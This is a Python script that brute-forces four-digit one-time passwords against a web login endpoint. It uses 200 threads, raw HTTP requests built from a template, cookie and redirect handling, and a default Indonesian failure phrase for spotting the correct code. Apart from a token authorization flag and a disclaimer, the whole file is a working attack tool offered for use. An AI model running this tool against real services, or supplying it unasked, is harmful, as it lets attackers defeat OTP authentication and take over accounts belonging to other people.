#!/usr/bin/env python3
"""
Simple 4-digit OTP bruteforce using raw HTTP/1.1 requests.
- Reads a raw HTTP request template from `request_tmpl.txt` which must contain
  an OTP placeholder enclosed between two '§' characters, e.g.:

    POST /login HTTP/1.1
    Host: example.com
    Content-Type: application/x-www-form-urlencoded
    Connection: close
    
    otp=§0000§

  The content between the two '§' characters will be replaced with each OTP
  (0000..9999). If no '§' markers are found, the script will attempt to
  replace the literal string "$otp".

- Starts 200 worker threads by default. Each worker pulls OTPs from a queue
  and sleeps `--interval` seconds between requests (default 1.0).
- Logs results in a Burp-like CSV with columns:
  Request, Payload, Status Code, Response Received, Error, Timeout, Length, Comment
  CSV filename uses format YYYYMMDDhhmm.csv (e.g. 202601031230.csv)

Usage:
  python pybruteotp4.py --request-tmpl request_tmpl.txt --threads 200 --interval 1 --csv

Note: This is a powerful tool; ensure you are authorized to test the target.
"""

from __future__ import annotations
import argparse
import socket
import ssl
import threading
import queue
import csv
import time
from datetime import datetime
import sys
from typing import Optional
import gzip
import zlib
from urllib.parse import urlparse
try:
    import brotli  # type: ignore
except Exception:
    brotli = None

LOCK = threading.Lock()
STOP = threading.Event()


def load_request_template(path: str) -> str:
    with open(path, 'r', encoding='utf-8', newline='') as f:
        content = f.read()
    # Normalize newlines to CRLF (\r\n) to make header parsing robust
    content = content.replace('\r\n', '\n').replace('\r', '\n').replace('\n', '\r\n')
    return content


def build_request_from_template(tmpl: str, otp: str) -> bytes:
    # Prefer markers '§...§' if present
    if '§' in tmpl:
        first = tmpl.find('§')
        second = tmpl.find('§', first + 1)
        if first != -1 and second != -1:
            # Replace the content between the two markers and remove the markers
            new = tmpl[:first] + otp + tmpl[second+1:]
        else:
            new = tmpl.replace('$otp', otp)
    else:
        new = tmpl.replace('$otp', otp)

    # Split headers and body
    if '\r\n\r\n' in new:
        header_part, body = new.split('\r\n\r\n', 1)
    else:
        header_part, body = new, ''

    # Ensure Connection: close header exists and Content-Length is correct
    headers = header_part.split('\r\n')
    # Add Connection: close if missing
    has_conn = any(h.lower().startswith('connection:') for h in headers[1:])
    if not has_conn:
        headers.insert(1, 'Connection: close')
    # Find and replace Content-Length or add it if missing
    body_bytes = body.encode('utf-8')
    cl_found = False
    for i, h in enumerate(headers[1:], start=1):
        if h.lower().startswith('content-length:'):
            headers[i] = f'Content-Length: {len(body_bytes)}'
            cl_found = True
            break
    if not cl_found:
        headers.insert(1, f'Content-Length: {len(body_bytes)}')

    request_str = '\r\n'.join(headers) + '\r\n\r\n' + body
    return request_str.encode('utf-8')


def parse_host_port(tmpl: str) -> tuple[str, int, bool]:
    # Look for Host header
    host = None
    for line in tmpl.split('\r\n'):
        if line.lower().startswith('host:'):
            host = line.split(':', 1)[1].strip()
            break
    if not host:
        raise ValueError('No Host header found in template')
    if ':' in host:
        h, p = host.rsplit(':', 1)
        return h, int(p), (int(p) == 443)
    return host, 80, False


def recv_all(conn: socket.socket, timeout: float = 2.0) -> bytes:
    conn.settimeout(timeout)
    data = bytearray()
    try:
        while True:
            chunk = conn.recv(4096)
            if not chunk:
                break
            data.extend(chunk)
    except socket.timeout:
        # partial read OK
        pass
    return bytes(data)


def extract_status_code(resp: bytes) -> Optional[int]:
    try:
        first_line = resp.split(b'\r\n', 1)[0]
        parts = first_line.split()
        if len(parts) >= 2 and parts[0].startswith(b'HTTP/'):
            return int(parts[1])
    except Exception:
        pass
    return None


def parse_http_response(resp: bytes) -> tuple[str, dict, bytes]:
    """Return (status_line:str, headers:dict, body:bytes).

    Note: `Set-Cookie` headers are preserved as a list under the key 'set-cookie'
    if multiple cookies are present.
    """
    headers: dict = {}
    try:
        head, body = resp.split(b'\r\n\r\n', 1)
    except ValueError:
        # no body
        head = resp
        body = b''
    lines = head.split(b'\r\n')
    status_line = lines[0].decode('utf-8', errors='replace') if lines else ''
    for h in lines[1:]:
        if b':' in h:
            k, v = h.split(b':', 1)
            key = k.decode('utf-8', errors='replace').strip().lower()
            val = v.decode('utf-8', errors='replace').strip()
            if key == 'set-cookie':
                # Preserve multiple Set-Cookie headers as a list
                if 'set-cookie' in headers:
                    if isinstance(headers['set-cookie'], list):
                        headers['set-cookie'].append(val)
                    else:
                        headers['set-cookie'] = [headers['set-cookie'], val]
                else:
                    headers['set-cookie'] = val
            else:
                headers[key] = val
    return status_line, headers, body


def decompress_body(body: bytes, headers: dict) -> bytes:
    enc = headers.get('content-encoding', '').lower()
    try:
        if enc == 'gzip' or (len(body) >= 2 and body[:2] == b'\x1f\x8b'):
            return gzip.decompress(body)
        if enc == 'deflate':
            try:
                return zlib.decompress(body)
            except Exception:
                return zlib.decompress(body, -zlib.MAX_WBITS)
        if enc == 'br' and brotli:
            return brotli.decompress(body)
    except Exception:
        # If decompression fails, return original body
        return body
    return body


def csv_writer(filename: str, header: list[str]):
    f = open(filename, 'w', newline='', encoding='utf-8')
    writer = csv.writer(f)
    writer.writerow(header)
    f.flush()
    return f, writer


def append_csv_row(writer, row):
    with LOCK:
        writer.writerow(row)


def worker_loop(name: int, q: queue.Queue, tmpl: str, host: str, port: int, use_ssl: bool, interval: float, csv_writer_obj: Optional[tuple] = None, stop_on_success: bool = False, failure_phrase: str = '', continue_on_success: bool = False, retries: int = 2, retry_delay: float = 0.5, follow_redirects: bool = False, max_redirects: int = 5, preserve_method_on_redirects: bool = False):
    f, writer = csv_writer_obj if csv_writer_obj else (None, None)
    while True:
        if STOP.is_set():
            return
        try:
            otp = q.get(block=False)
        except queue.Empty:
            return
        request_bytes = build_request_from_template(tmpl, otp)
        request_preview = request_bytes.decode('utf-8', errors='replace')[:2000]
        status = None
        response_received = ''
        err = ''
        timeout_flag = False
        length = 0
        comment = ''
        # Attempt request and retry when length == 0 up to `retries` times
        attempt = 0
        timeout_flag = False
        err = ''
        status = None
        response_received = ''
        length = 0
        # Prepare initial request text and track redirect chain if requested
        req_text = request_bytes.decode('utf-8', errors='replace')
        # Extract initial request-line and host
        first_line = req_text.split('\r\n', 1)[0]
        parts = first_line.split()
        method = parts[0] if parts else 'POST'
        path = parts[1] if len(parts) > 1 else '/'
        cur_host = host
        cur_port = port
        cur_ssl = use_ssl
        redirects = 0
        total_attempts = 0
        response_received = ''
        status = None
        # Cookie jar for this worker/attempt; updated from Set-Cookie headers
        cookie_jar: dict[str, str] = {}
        # Track the previous URL to set Referer on redirects
        prev_url: Optional[str] = None

        while True:
            # Build request for current host/path
            # Replace request line path and Host header in template text
            send_text = req_text
            # Replace path in request-line
            send_text = send_text.replace(first_line, f"{method} {path} HTTP/1.1")
            # Update or insert Host header (must not replace the request-line)
            lines = send_text.split('\r\n')
            lines[0] = f"{method} {path} HTTP/1.1"
            found = False
            cookie_idx = None
            referer_idx = None
            for i in range(1, len(lines)):
                low = lines[i].lower()
                if low.startswith('host:'):
                    lines[i] = (f"Host: {cur_host}:{cur_port}" if cur_port not in (80, 443) else f"Host: {cur_host}")
                    found = True
                if low.startswith('cookie:'):
                    cookie_idx = i
                if low.startswith('referer:'):
                    referer_idx = i
            if not found:
                # insert after request line
                lines.insert(1, (f"Host: {cur_host}:{cur_port}" if cur_port not in (80, 443) else f"Host: {cur_host}"))
                # adjust indices when we inserted a header
                cookie_idx = cookie_idx + 1 if cookie_idx is not None else None
                referer_idx = referer_idx + 1 if referer_idx is not None else None

            # Insert or update Cookie header from cookie_jar if present
            if cookie_jar:
                cookie_header = '; '.join([f"{k}={v}" for k, v in cookie_jar.items()])
                if cookie_idx is not None:
                    lines[cookie_idx] = f"Cookie: {cookie_header}"
                else:
                    # insert after Host header
                    lines.insert(2, f"Cookie: {cookie_header}")
            # Insert or update Referer header when following redirects
            if prev_url:
                if referer_idx is not None:
                    lines[referer_idx] = f"Referer: {prev_url}"
                else:
                    # insert after Host/Cookie headers
                    insert_pos = 2 if not cookie_jar else 3
                    lines.insert(insert_pos, f"Referer: {prev_url}")

            send_text = '\r\n'.join(lines)
            send_bytes = send_text.encode('utf-8')

            try:
                with socket.create_connection((cur_host, cur_port), timeout=5) as s:
                    if cur_ssl:
                        context = ssl.create_default_context()
                        with context.wrap_socket(s, server_hostname=cur_host) as ss:
                            ss.sendall(send_bytes)
                            resp = recv_all(ss)
                    else:
                        s.sendall(send_bytes)
                        resp = recv_all(s)
                raw_status_line, resp_headers, resp_body = parse_http_response(resp)
                # Update cookie jar from Set-Cookie headers (if any)
                if 'set-cookie' in resp_headers:
                    sc = resp_headers['set-cookie']
                    cookies = sc if isinstance(sc, list) else [sc]
                    for c in cookies:
                        # Take the cookie name=value before any attributes
                        pair = c.split(';', 1)[0].strip()
                        if '=' in pair:
                            k, v = pair.split('=', 1)
                            cookie_jar[k] = v
                # Decompress body if needed
                try:
                    body = decompress_body(resp_body, resp_headers)
                except Exception:
                    body = resp_body
                # Compose full response text (status line + headers + body)
                headers_text = '\r\n'.join([f"{k}: {v}" for k, v in resp_headers.items()])
                full_response = raw_status_line + '\r\n' + headers_text + '\r\n\r\n' + (body.decode('utf-8', errors='replace') if isinstance(body, (bytes, bytearray)) else str(body))
                length = len(resp)
                response_received = full_response
                status = extract_status_code(resp)
                err = ''
                timeout_flag = False
                # track previous URL for Referer header when following redirects
                prev_url = f"{'https' if cur_ssl else 'http'}://{cur_host}{path}"
            except socket.timeout as e:
                err = str(e)
                timeout_flag = True
                length = 0
                response_received = ''
                status = None
                body = b''
                resp_headers = {}
            except Exception as e:
                err = str(e)
                timeout_flag = False
                length = 0
                response_received = ''
                status = None
                body = b''
                resp_headers = {}
            total_attempts += 1

            # Handle redirects if enabled
            if follow_redirects and status and 300 <= status < 400 and 'location' in resp_headers and redirects < max_redirects:
                loc = resp_headers['location']
                parsed = urlparse(loc)
                if parsed.scheme:
                    # absolute URL
                    cur_ssl = parsed.scheme.lower() == 'https'
                    cur_host = parsed.hostname or cur_host
                    cur_port = parsed.port or (443 if cur_ssl else 80)
                    path = parsed.path or '/'
                    if parsed.query:
                        path += '?' + parsed.query
                else:
                    # relative location
                    path = loc if loc.startswith('/') else ('/' + loc)
                redirects += 1
                # Per RFC and common practice: 301/302/303 responses typically
                # should be followed with GET (no body). 307/308 preserve method.
                if status in (301, 302, 303) and method.upper() != 'GET' and not preserve_method_on_redirects:
                    method = 'GET'
                    # Remove request body and set Content-Length: 0 in req_text
                    parts = req_text.split('\r\n\r\n', 1)
                    header_part = parts[0]
                    headers = header_part.split('\r\n')
                    # Update or insert Content-Length header
                    cl_found_idx = None
                    for i, h in enumerate(headers[1:], start=1):
                        if h.lower().startswith('content-length:'):
                            headers[i] = 'Content-Length: 0'
                            cl_found_idx = i
                            break
                    if cl_found_idx is None:
                        headers.insert(1, 'Content-Length: 0')
                    # Rebuild req_text (headers only, no body)
                    req_text = '\r\n'.join(headers) + '\r\n\r\n'
                    first_line = req_text.split('\r\n', 1)[0]
                # continue loop to follow
                continue

            # If length is zero and we have retries left, retry
            if length == 0 and attempt < retries:
                attempt += 1
                if not continue_on_success:
                    print(f"[!] Zero-length response for {otp}, retrying ({attempt}/{retries}) after {retry_delay}s")
                time.sleep(retry_delay)
                continue
            break
        # total_attempts already computed above

        total_attempts = attempt + 1
        # Determine success if requested (search the full response text)
        is_success = False
        if stop_on_success:
            if failure_phrase:
                if failure_phrase not in response_received:
                    is_success = True
            else:
                if not timeout_flag and length > 0:
                    is_success = True
        # Write CSV row
        if writer:
            comment = f"attempts={total_attempts}"
            # Truncate response for CSV preview to keep files reasonable (but include full response).
            response_preview = response_received[:20000] if response_received else ''
            row = [
                request_preview,
                otp,
                status if status is not None else '',
                response_preview,
                err,
                '1' if timeout_flag else '',
                length,
                comment,
            ]
            append_csv_row(writer, row)
            if f:
                f.flush()
        # Handle success
        if is_success:
            print(f"[ALERT] OTP candidate found: {otp} (status={status}, length={length})")
            # Log a success comment row for clarity
            if writer:
                success_row = [request_preview, otp, status if status is not None else '', response_received, err, '1' if timeout_flag else '', length, f'SUCCESS (attempts={total_attempts})']
                append_csv_row(writer, success_row)
                if f:
                    f.flush()
            # If configured to stop on success, set STOP and exit; otherwise continue
            if not continue_on_success:
                STOP.set()
                q.task_done()
                return
            # otherwise, continue processing remaining payloads

        q.task_done()
        time.sleep(interval)


def main():
    p = argparse.ArgumentParser()
    p.add_argument('--request-tmpl', default='request_tmpl.txt', help='Path to raw HTTP request template containing OTP between § markers')
    p.add_argument('--threads', type=int, default=200, help='Number of worker threads (default: 200)')
    p.add_argument('--interval', type=float, default=1.0, help='Seconds to wait between requests per thread (default: 1.0)')
    p.add_argument('--csv', dest='csv', action='store_true', help='Save results to CSV (legacy flag; saving is enabled by default)')
    p.add_argument('--no-csv', dest='no_csv', action='store_true', help='Do not save results to CSV')
    p.add_argument('--output', default='', help='CSV output filename; default is YYYYMMDDhhmm.csv')
    p.add_argument('--ssl', action='store_true', help='Use SSL/TLS (connect to port 443)')
    p.add_argument('--preview', type=int, default=0, help='If >0, print the first N generated requests and exit (no network preview)')
    p.add_argument('--stop-on-success', action='store_true', dest='stop_on_success', help='Stop all workers when a successful response is detected')
    p.add_argument('--continue-on-success', action='store_true', dest='continue_on_success', help='Log successful payloads but continue bruteforcing remaining payloads')
    p.add_argument('--failure-phrase', default='OTP Salah. Coba lagi.', help='Phrase that indicates a failed OTP when present in the response body; if not present, treat as success')
    p.add_argument('--retries', type=int, default=2, help='Number of retries when response length is 0 (default: 2)')
    p.add_argument('--retry-delay', type=float, default=0.5, help='Seconds to wait between retries (default: 0.5)')
    p.add_argument('--follow-redirects', action='store_true', dest='follow_redirects', help='Automatically follow HTTP redirects (Location header) up to --max-redirects')
    p.add_argument('--max-redirects', type=int, default=5, help='Maximum redirects to follow when --follow-redirects is enabled')
    p.add_argument('--preserve-method-on-redirects', action='store_true', dest='preserve_method_on_redirects', help='Do not convert 301/302/303 to GET; preserve the original method when following redirects')
    p.add_argument('--limit', type=int, default=0, help='Limit number of payloads to try (0 = all 10000)')
    p.add_argument('--simulate', type=int, default=0, help='Simulate N requests and write CSV locally (no network)')
    p.add_argument('--confirm-authorized', action='store_true', help='Confirm you are authorized to test')
    args = p.parse_args()

    if args.preview <= 0 and not args.confirm_authorized:
        print('[!] You must confirm authorization with --confirm-authorized', file=sys.stderr)
        sys.exit(1) 

    tmpl = load_request_template(args.request_tmpl)
    host, port, tmpl_ssl = parse_host_port(tmpl)
    use_ssl = args.ssl or tmpl_ssl
    if tmpl_ssl and not args.ssl:
        print('[INFO] Host header contains port 443; enabling SSL')
        use_ssl = True

    # Preview mode: print first N generated requests and exit (no network)
    if args.preview > 0:
        count = min(args.preview, 10000)
        print(f'[INFO] Preview mode: printing first {count} generated requests (no network).')
        for i in range(count):
            otp = f"{i:04d}"
            req = build_request_from_template(tmpl, otp)
            print('\n' + '='*40)
            print(f'Preview {i+1}/{count} - payload: {otp}')
            print(req.decode('utf-8', errors='replace'))
        sys.exit(0)

    # Prepare queue with OTPs (respect --limit)
    q: queue.Queue[str] = queue.Queue()
    max_payloads = args.limit if args.limit and args.limit > 0 else 10000
    for i in range(max_payloads):
        q.put(f"{i:04d}")
    if args.limit and args.limit > 0:
        print(f"[INFO] Limiting payloads to first {max_payloads} values")

    csv_file = None
    writer = None
    # CSV is enabled by default; use --no-csv to disable
    save_csv = not getattr(args, 'no_csv', False)
    out = args.output or (datetime.now().strftime('%Y%m%d%H%M') + '.csv')
    if save_csv:
        csv_file, writer = csv_writer(out, ['Request', 'Payload', 'Status Code', 'Response Received', 'Error', 'Timeout', 'Length', 'Comment'])
        print(f"[INFO] Logging attempts to CSV: {out}")

    # Simulation mode: generate N rows locally and exit (no network). Useful to verify CSV output.
    if args.simulate and args.simulate > 0:
        count = min(args.simulate, max_payloads)
        print(f"[INFO] Simulation mode: writing {count} simulated rows to {out}")
        for i in range(count):
            otp = f"{i:04d}"
            req = build_request_from_template(tmpl, otp)
            request_preview = req.decode('utf-8', errors='replace')[:2000]
            # For simulation, make the last row a success (no failure phrase)
            if i == count - 1:
                response_received = 'SIMULATED SUCCESS RESPONSE'
                comment = 'SIMULATED_SUCCESS'
            else:
                response_received = args.failure_phrase
                comment = ''
            status = 200
            err = ''
            timeout_flag = False
            length = len(response_received.encode('utf-8'))
            if save_csv:
                row = [request_preview, otp, status, response_received, err, '1' if timeout_flag else '', length, comment]
                append_csv_row(writer, row)
                if csv_file:
                    csv_file.flush()
        print('[INFO] Simulation complete')
        if csv_file:
            csv_file.close()
        sys.exit(0)

    threads = []
    for n in range(args.threads):
        t = threading.Thread(
            target=worker_loop,
            args=(n, q, tmpl, host, port, use_ssl, args.interval, (csv_file, writer) if save_csv else None, args.stop_on_success, args.failure_phrase, args.continue_on_success, args.retries, args.retry_delay, args.follow_redirects, args.max_redirects, args.preserve_method_on_redirects),
            daemon=True,
        )
        t.start()
        threads.append(t)

    try:
        # Wait for queue to be processed or stop event
        while any(t.is_alive() for t in threads):
            if STOP.is_set():
                break
            time.sleep(0.1)
        if not STOP.is_set():
            q.join()
    except KeyboardInterrupt:
        STOP.set()
        print('\n[!] Interrupted by user', file=sys.stderr)
    finally:
        # Give threads a moment to finish
        for t in threads:
            t.join(timeout=0.1)
        if csv_file:
            csv_file.close()

    if STOP.is_set():
        print('[+] Stopped early due to success or interrupt')
    else:
        print('[+] Finished')


if __name__ == '__main__':
    main()
